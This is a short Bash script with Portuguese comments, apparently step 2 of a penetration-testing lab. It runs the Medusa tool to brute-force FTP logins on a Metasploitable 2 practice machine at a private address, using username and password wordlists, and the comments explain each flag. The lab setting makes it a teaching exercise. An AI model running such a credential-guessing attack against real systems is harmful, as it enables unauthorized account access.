#!/bin/bash
# =====================================================================
# 02_bruteforce_ftp.sh
# Etapa 2 - Força bruta no serviço FTP (porta 21) da Metasploitable 2
# Ferramenta: Medusa
# =====================================================================

ALVO="192.168.56.102"
USUARIOS="../listas_palavras/usuarios.txt"
SENHAS="../listas_palavras/senhas.txt"

echo "[*] Iniciando ataque de força bruta via FTP em $ALVO..."

# -h : host alvo
# -U : arquivo de lista de palavras de usuários
# -P : arquivo de lista de palavras de senhas
# -M : módulo do serviço (ftp)
# -t : threads (tentativas simultâneas)
# -f : para assim que encontrar a primeira credencial válida
medusa -h "$ALVO" -U "$USUARIOS" -P "$SENHAS" -M ftp -t 3 -f

echo "[*] Ataque finalizado. Verifique a saída acima para credenciais válidas (ACCOUNT FOUND)."
